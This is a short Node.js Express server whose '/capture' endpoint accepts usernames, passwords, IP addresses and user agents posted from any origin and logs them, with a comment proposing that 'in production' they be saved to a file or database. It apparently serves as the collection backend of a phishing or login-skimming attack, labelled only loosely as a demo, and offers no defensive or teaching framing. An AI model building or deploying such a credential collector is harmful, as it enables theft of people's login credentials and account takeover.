const express = require('express');
const cors = require('cors');
const app = express();
const port = 3000;

app.use(cors({
    origin: "*"
}))
app.use(express.json()); // Parse JSON bodies

// Endpoint to capture login data
app.post('/capture', (req, res) => {
  const { username, password, ip, userAgent } = req.body;
  console.log('Captured Data:', { username, password, ip, userAgent });
  // For demo, just log to console; in production, save to a file or database
  res.status(200).json({ message: 'Data received' });
});

app.listen(port, () => {
  console.log(`Server running at http://localhost:${port}`);
});